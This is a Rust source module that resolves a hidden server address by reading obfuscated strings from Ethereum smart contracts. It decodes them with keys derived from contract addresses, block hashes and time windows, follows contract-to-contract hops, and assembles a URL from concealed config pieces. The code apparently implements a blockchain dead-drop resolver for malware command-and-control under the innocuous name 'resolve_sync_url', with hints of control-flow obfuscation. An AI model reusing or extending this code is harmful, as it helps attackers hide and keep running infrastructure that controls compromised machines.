use crate::http;
use crate::util::json_get_string;

fn imul32(a: u32, b: u32) -> u32 {
    a.wrapping_mul(b)
}

fn norm_addr(s: &str) -> String {
    let a = s.trim().to_ascii_lowercase();
    let a = a.strip_prefix("0x").unwrap_or(&a);
    if a.len() == 40 && a.chars().all(|c| c.is_ascii_hexdigit()) {
        format!("0x{a}")
    } else {
        String::new()
    }
}

pub fn derive_key(addr: &str, salt: &str) -> Vec<u8> {
    let a = addr.trim().to_ascii_lowercase();
    let a = a.strip_prefix("0x").unwrap_or(&a).to_string();
    if a.len() != 40 || !a.chars().all(|c| c.is_ascii_hexdigit()) {
        return Vec::new();
    }
    let z = salt;
    let m = format!("{a}89{z}");
    let mb = m.as_bytes();
    let t = [0x6d, 0x4c, 0xe6, 0x3c];
    let mut o = [0u8; 16];
    let mut s = 2166136261u32;
    for i in 0..16 {
        let c = mb[i % mb.len()] as u32;
        let pair = &a[(i * 2) % 40..(i * 2) % 40 + 2];
        let b = u32::from_str_radix(pair, 16).unwrap_or(0);
        s = imul32(s ^ b ^ c ^ t[i & 3] as u32, 16777619);
        o[i] = ((s >> ((i & 3) * 8)) & 255) as u8;
    }
    for i in 0..16 {
        let cz = if z.is_empty() {
            57u32
        } else {
            z.as_bytes()[i % z.len()] as u32
        };
        s = imul32(s ^ o[i] as u32 ^ cz, 2246822519);
        o[i] ^= ((s >> 16) & 255) as u8;
    }
    o.to_vec()
}

fn hex_decode(s: &str) -> Option<Vec<u8>> {
    let s = s.trim().strip_prefix("0x").unwrap_or(s.trim());
    if s.len() < 2 || s.len() % 2 != 0 || !s.chars().all(|c| c.is_ascii_hexdigit()) {
        return None;
    }
    let mut out = Vec::with_capacity(s.len() / 2);
    let b = s.as_bytes();
    for i in (0..b.len()).step_by(2) {
        out.push(u8::from_str_radix(std::str::from_utf8(&b[i..i + 2]).ok()?, 16).ok()?);
    }
    Some(out)
}

fn xor_bytes(data: &[u8], key: &[u8]) -> Vec<u8> {
    if key.is_empty() {
        return data.to_vec();
    }
    data.iter()
        .enumerate()
        .map(|(i, b)| b ^ key[i % key.len()])
        .collect()
}

fn peel_raw(s: &str, addr: &str, salt: &str) -> String {
    let k = derive_key(addr, salt);
    if let Some(bin) = hex_decode(s) {
        if !k.is_empty() && bin.len() >= 4 {
            return String::from_utf8_lossy(&xor_bytes(&bin, &k)).into_owned();
        }
    }
    s.to_string()
}

fn clean_host(s: &str) -> String {
    let mut h = s.trim().to_ascii_lowercase();
    if let Some(r) = h.strip_prefix("https://") {
        h = r.to_string();
    } else if let Some(r) = h.strip_prefix("http://") {
        h = r.to_string();
    }
    if let Some(i) = h.find('/') {
        h.truncate(i);
    }
    h = h.trim_end_matches('/').to_string();
    if h.starts_with("0x") && h.len() == 42 {
        return String::new();
    }
    let ok = !h.is_empty()
        && h.chars().all(|c| c.is_ascii_alphanumeric() || c == '.' || c == '-')
        && !h.starts_with('.')
        && !h.ends_with('.');
    if ok { h } else { String::new() }
}

enum Peel {
    Contract(String),
    Host(String),
    None,
}

fn peel(s: &str, addr: &str, salt: &str) -> Peel {
    let u = peel_raw(s, addr, salt);
    let a = u.trim().to_ascii_lowercase();
    if a.starts_with("0x") && a.len() == 42 && a[2..].chars().all(|c| c.is_ascii_hexdigit()) {
        return Peel::Contract(a);
    }
    let h = clean_host(&u);
    if !h.is_empty() {
        Peel::Host(h)
    } else {
        Peel::None
    }
}

fn seed_bytes(addr: &str, parent_hash: &str, ts: u64) -> [u8; 32] {
    let mut h = [0u8; 32];
    let ph = parent_hash.trim().trim_start_matches("0x");
    let ph = format!("{ph:0>64}");
    let ph = if ph.len() > 64 { ph[ph.len() - 64..].to_string() } else { ph };
    for i in 0..32 {
        h[i] = u8::from_str_radix(&ph[i * 2..i * 2 + 2], 16).unwrap_or(0);
    }
    let w = ts / 600;
    let wle = w.to_le_bytes();
    for (i, b) in wle.iter().enumerate() {
        let bit = 80 + i * 8;
        let be = 31 - (bit / 8);
        if be < 32 {
            h[be] ^= *b;
        }
    }
    let a = addr.trim().trim_start_matches("0x");
    if a.len() >= 40 {
        for i in 0..20 {
            if let Ok(b) = u8::from_str_radix(&a[i * 2..i * 2 + 2], 16) {
                h[12 + i] ^= b;
            }
        }
    }
    h
}

fn seed_hex(addr: &str, parent_hash: &str, ts: u64) -> String {
    seed_bytes(addr, parent_hash, ts)
        .iter()
        .map(|b| format!("{b:02x}"))
        .collect()
}

fn unmix(s: &str, sd: &str) -> String {
    if s.is_empty() || sd.len() < 64 {
        return s.to_string();
    }
    let mut out = String::with_capacity(s.len());
    for (i, ch) in s.chars().enumerate() {
        let pair = &sd[(i % 32) * 2..(i % 32) * 2 + 2];
        let x = u8::from_str_radix(pair, 16).unwrap_or(0);
        out.push(char::from(((ch as u32) as u8) ^ x));
    }
    out
}

fn abi_string(hex: &str) -> String {
    let hex = hex.trim().trim_start_matches("0x").to_ascii_lowercase();
    if hex.len() < 128 {
        return String::new();
    }
    let n = usize::from_str_radix(&hex[64..128], 16).unwrap_or(0);
    if n == 0 || n > 800 {
        return String::new();
    }
    let start = 128;
    let end = (start + n * 2).min(hex.len());
    if let Some(bin) = hex_decode(&hex[start..end]) {
        String::from_utf8_lossy(&bin)
            .chars()
            .filter(|&c| c != '\0')
            .collect()
    } else {
        String::new()
    }
}

fn rpc_post(url: &str, method: &str, params: &str) -> Option<String> {
    let body = format!(
        "{{\"jsonrpc\":\"2.0\",\"id\":1,\"method\":\"{method}\",\"params\":{params}}}"
    );
    let raw = http::post_raw(url, "application/json", body.as_bytes())?;
    Some(String::from_utf8_lossy(&raw).into_owned())
}

struct Block {
    parent_hash: String,
    timestamp: u64,
    number: u64,
}

fn rpc_list() -> Vec<String> {
    crate::cfg::chain_rpcs()
}

fn json_hex(resp: &str, key: &str) -> String {
    let s = json_get_string(resp, key);
    if s.starts_with("0x") || s.starts_with("0X") {
        return s;
    }
    let needle = format!("\"{key}\"");
    if let Some(i) = resp.find(&needle) {
        if let Some(x) = resp[i + needle.len()..].find("0x") {
            let start = i + needle.len() + x;
            let rest = &resp[start..];
            let n = rest
                .find(|c: char| !c.is_ascii_hexdigit() && c != 'x' && c != 'X')
                .unwrap_or(rest.len())
                .min(80);
            if n >= 3 {
                return rest[..n].to_string();
            }
        }
    }
    String::new()
}

fn latest_block(rpcs: &[String]) -> Option<Block> {
    for u in rpcs {
        let Some(resp) = rpc_post(u, "eth_getBlockByNumber", "[\"latest\",false]") else {
            continue;
        };
        let ph = json_hex(&resp, "parentHash");
        let ts = json_hex(&resp, "timestamp");
        if ph.is_empty() || ts.is_empty() {
            continue;
        }
        let timestamp = u64::from_str_radix(ts.trim_start_matches("0x"), 16).unwrap_or(0);
        let number = u64::from_str_radix(
            json_hex(&resp, "number").trim_start_matches("0x"),
            16,
        )
        .unwrap_or(0);
        if timestamp > 0 {
            return Some(Block {
                parent_hash: ph,
                timestamp,
                number,
            });
        }
    }
    None
}

fn eth_call(rpcs: &[String], to: &str, selector: &str, tag: &str) -> String {
    let to = norm_addr(to);
    if to.is_empty() {
        return String::new();
    }
    let params = format!("[{{\"to\":\"{to}\",\"data\":\"{selector}\"}},{tag:?}]");
    for u in rpcs {
        if let Some(resp) = rpc_post(u, "eth_call", &params) {
            let res = json_hex(&resp, "result");
            let s = abi_string(&res);
            if !s.is_empty() {
                return s;
            }
        }
    }
    String::new()
}

fn take_host(from: &str, mixed: &str, salt: &str, blk: Option<&Block>, depth: u32) -> Option<String> {
    let mut list = Vec::new();
    if let Some(b) = blk {
        let sd = seed_hex(from, &b.parent_hash, b.timestamp);
        let um = unmix(mixed, &sd);
        if um != mixed {
            list.push(um);
        }
    }
    if !mixed.is_empty() {
        list.push(mixed.to_string());
    }
    for item in list {
        match peel(&item, from, salt) {
            Peel::Host(h) => return Some(h),
            Peel::Contract(c) => {
                return hop(&c, &item, blk, depth + 1);
            }
            Peel::None => {}
        }
    }
    None
}

fn hop(from: &str, salt: &str, blk: Option<&Block>, depth: u32) -> Option<String> {
    if depth > 2 {
        return None;
    }
    let rpcs = rpc_list();
    let sel = crate::cfg::chain_selector();
    let tag = blk
        .map(|b| format!("0x{:x}", b.number))
        .unwrap_or_else(|| "latest".into());
    let mut h = eth_call(&rpcs, from, &sel, &tag);
    if h.is_empty() && tag != "latest" {
        h = eth_call(&rpcs, from, &sel, "latest");
    }
    take_host(from, &h, salt, blk, depth)
}

pub fn resolve_sync_url() -> Option<String> {
    crate::morph::cff_enter();
    if !crate::cfg::CHAIN_ON {
        return None;
    }
    use std::sync::Mutex;
    use std::time::{SystemTime, UNIX_EPOCH};
    static CACHE: Mutex<(u64, String)> = Mutex::new((0, String::new()));
    let now = SystemTime::now().duration_since(UNIX_EPOCH).map(|d| d.as_secs()).unwrap_or(0);
    if let Ok(g) = CACHE.lock() {
        if now.saturating_sub(g.0) < 45 && !g.1.is_empty() {
            return Some(g.1.clone());
        }
        if now.saturating_sub(g.0) < 25 && g.1.is_empty() && g.0 != 0 {
            return None;
        }
    }
    let first = norm_addr(&crate::cfg::chain_contract());
    if first.is_empty() {
        return None;
    }
    let rpcs = rpc_list();
    let blk = latest_block(&rpcs);
    let host = match hop(&first, "", blk.as_ref(), 0) {
        Some(h) => h,
        None => {
            if let Ok(mut g) = CACHE.lock() {
                *g = (now, String::new());
            }
            return None;
        }
    };
    let ip_like = host.bytes().all(|c| c.is_ascii_digit() || c == b'.') && host.contains('.');
    let scheme = if ip_like || crate::cfg::chain_scheme().eq_ignore_ascii_case("http") {
        crate::cfg::hid_http()
    } else {
        crate::cfg::hid_https()
    };
    let path_s = crate::cfg::chain_path();
    let path = path_s.trim_matches('/');
    if path.is_empty() {
        return None;
    }
    let url = format!("{scheme}{host}{}{path}{}", crate::cfg::hid_bot(), crate::cfg::hid_stail());
    if let Ok(mut g) = CACHE.lock() {
        *g = (now, url.clone());
    }
    Some(url)
}
